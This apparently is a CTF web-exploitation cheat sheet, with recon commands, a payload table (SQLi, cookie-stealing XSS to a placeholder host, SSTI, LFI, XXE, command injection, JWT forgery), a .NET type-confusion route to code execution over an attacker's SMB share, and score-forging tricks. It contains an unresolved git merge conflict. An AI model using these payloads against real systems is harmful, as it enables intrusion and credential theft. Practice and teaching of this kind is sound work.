# Web

Script skeleton: `rangekit/ctf/templates/web_session.py` (`BURP=1` sends it through Burp, `INSECURE=1` accepts a self-signed certificate).

## Recon

```bash
curl -si http://t/ | head -30             # headers: server, cookies, framework
curl -s http://t/robots.txt ; curl -s http://t/.git/HEAD ; curl -s http://t/sitemap.xml
ffuf -u http://t/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,204,301,302,403
whatweb http://t/
```

Read the page source and every JS file (endpoints, keys, commented-out code). Source code given? Read it before fuzzing.

Run `curl -si` on **every** URL you come across in the first round (links, redirects, URLs in a history list or a log): a cookie, a header or an error page can hold the answer, and a browser hides it. Keep the full response in a file; do not keep only your summary of it.

## Vulnerability shortlist

| Sign | Try |
|---|---|
| `?id=`, search box | SQLi: `'`, `' OR 1=1-- -`, `sqlmap -u 'http://t/?id=1' --batch --dump` |
| reflected input | XSS: `<script>fetch('//YOUR/?c='+document.cookie)</script>`; check CSP |
| `{{7*7}}` shows `49` | SSTI (Jinja2): `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| file path / `?page=` | LFI: `../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php` |
| URL fetcher | SSRF: `http://127.0.0.1:<port>/`, `file:///etc/passwd`, cloud metadata `169.254.169.254` |
| ping / host field | command injection: `;id`, `$(id)`, `` `id` ``, `\|\|id` |
| file upload | `.php`, `.phtml`, double extension, `Content-Type` swap, polyglot image |
| XML input | XXE: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` |
| `pickle`, `unserialize`, `ObjectInputStream` | deserialization gadget |
| JWT | `alg: none`, weak secret (`hashcat -m 16500`), `kid` injection |
| Flask `session` cookie | `flask-unsign --decode --cookie '<c>'`, `--unsign --wordlist` |
| Starlette / FastAPI `session` cookie (looks the same as Flask) | `rangekit/ctf/helpers/session_key.py` tries both formats |
| SSO login (OIDC, Keycloak), roles, wallet or shop | `web-identity.md`: claim mapping, Keycloak checks, race test |
| Node / JSON merge | prototype pollution: `{"__proto__": {"admin": true}}` |

## Tools

- Burp Suite: Proxy history, Repeater for every interesting request, Intruder for small fuzzing.
- `jwt_tool`, `flask-unsign`, `sqlmap`, `ffuf`.
- `katana -u http://t/ -jc -d 2 -silent`: crawl with `-jc`, which parses JavaScript and can reveal endpoints the HTML never links (it found a hidden `/api/` path in a local test).
- `jwt_tool` on a very new Python (3.14 on a current Kali) can die with `configparser.InvalidWriteError` when it writes its config. If you see it, run the kit's `rangekit/ctf/helpers/jwt_tool_py314.py` with the same arguments (it finds `jwt_tool.py` through `$JWT_TOOL`, `~/ctf-tools` or `/opt`), or crack and forge with `pyjwt` and `hashcat -m 16500`. Not tested with every version.
- Windows `python` can be the Microsoft Store stub (exit code 49, runs nothing): run Python in Kali.
- A request bin for blind XSS/SSRF: webhook.site (online) or `python3 -m http.server` on a reachable host.

<<<<<<< HEAD
## .NET: the request names a class

Sign: a field such as `className` or `type` holds `Some.Namespace.Class`, on ASP.NET. Server code like this lets the client run `new <any type>(<my string>)`:

```csharp
Type t = Type.GetType(className, true);
object o = t.GetConstructor(new[] { typeof(string) }).Invoke(new object[] { message });
```

Find out what the server does with the name, one request at a time:

| Send | What it tells you |
|---|---|
| a class that does not exist | `TypeLoadException` with a stack trace: resolved by name, no allow list (the trace needs `customErrors` Off) |
| `System.Object` | `NullReferenceException` further down the handler: the type loaded, then something it lacks was used |
| `System.Version` + value `abc` | `ConstructorInfo.Invoke` above the handler frame: it calls a string constructor |
| `System.Uri, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089` + `http://a/b/../c` | `http://a/c` shown: the object's `ToString()` is the output |

- The offset after the handler frame (`+459`, `+623`) shows which step failed: compare it between inputs.
- Without an assembly name `Type.GetType` looks only in the calling assembly and `mscorlib`. Give the assembly-qualified name for everything else.
- `GetConstructor` also picks a constructor that takes `object` when no `string` one exists.

What to construct: do not stop at "which type returns file contents". Ask what each constructor does with the string while it runs: it can parse the file, and the path can be a UNC path to a share you control.

- `System.Resources.ResXResourceSet, System.Windows.Forms, ...` opens the named `.resx` and deserialises its `binary.base64` entries with `BinaryFormatter`: a `.resx` you control gives code execution.
- Payload: a `TypeConfuseDelegate` gadget (ysoserial.net). Build it on Windows with .NET Framework: the one built with Mono did not work.
- Check first that the target reaches port 445 outside: give it `\\portquiz.net\x` or your own host; a quick "network name is no longer available" error means the port was reached. `System.IO.StreamReader` + a UNC path then shows whether it can read your share.
- A public SMB share and any callback host are the user's to provide.

Observed on .NET Framework 4.8 under IIS. Other versions are not tested.
=======
## Trust-the-client scoring (client-side game + `/api/start` → `/api/submit` token)

Pattern: all game logic runs in browser JS, server only sees `start{id}→token` then `submit{name,score,token,id}`.
Score is attacker-controlled; the only defense is server-side validation of `score` vs. real elapsed time.

- **Find the tolerance, don't assume it's a ratio.** Bisect on `(claimed_score, real_wait)` pairs. It's often a
  **fixed additive slack** (e.g. "+30s of claimed score over real wait is fine, +60s isn't") rather than a multiplier —
  test both shapes before concluding.
- **There may be a second, independent check: token TTL.** Even with the correct slack, a submit can still fail once
  real elapsed time since `/api/start` passes some threshold — bisect that separately (binary search on real
  `Start-Sleep`/`time.sleep` duration). This caps how high a *forged* score can go; genuine real-time play has no such
  ceiling (score always equals real elapsed time, nothing to flag), which is why leaderboards can show scores far
  beyond what forging alone can reach.
- Don't flood a shared leaderboard with throwaway test entries (`ttl-60`, `ttl-180`, ...) — they're visible to every
  other player; clean up or get them overwritten before the real submission if the board is public/graded.

## Reading otherwise-scoped JS state without a reverse proxy

If a page's game/app state lives in closure-scoped `var`s (not on `window`), and you need to read/patch it on the
*live* site (not a copy) and `/api/...` calls must stay same-origin:

```js
var FROM = 'some-unique-snippet-that-appears-once-near-the-hook-point';
var html = await (await fetch('/', {cache: 'no-store'})).text();
var patched = html.replace(FROM, 'window.__hook&&window.__hook(...exposedVars);' + FROM);
document.open(); document.write(patched); document.close();   // reloads in-place, still same origin
```

Simpler than spinning up a Python `http.server` reverse-proxy (also viable, just more setup) when you can run this
directly in the target tab's console / `javascript_tool`.

## PowerShell 5.1 + curl.exe gotchas for scripted HTTP testing

- Inline `curl.exe -d "{...}"` in PS5.1 corrupts JSON via shell-escaping. Write the body with
  `ConvertTo-Json -Compress | Set-Content -Encoding utf8 file.json` then `curl.exe --data-binary "@file.json"`.
- Cloudflare (and similar) may block the default `urllib`/bare PowerShell User-Agent with a non-JSON error page.
  Always set an explicit `User-Agent: Mozilla/5.0 ...` header on scripted requests.
- `-SkipHttpErrorCheck` on `Invoke-WebRequest` is PS7+ only; on 5.1 just use `curl.exe` throughout.
>>>>>>> 8a5a923 (docs(tools): add trust-the-client scoring and dodge-bot patterns)
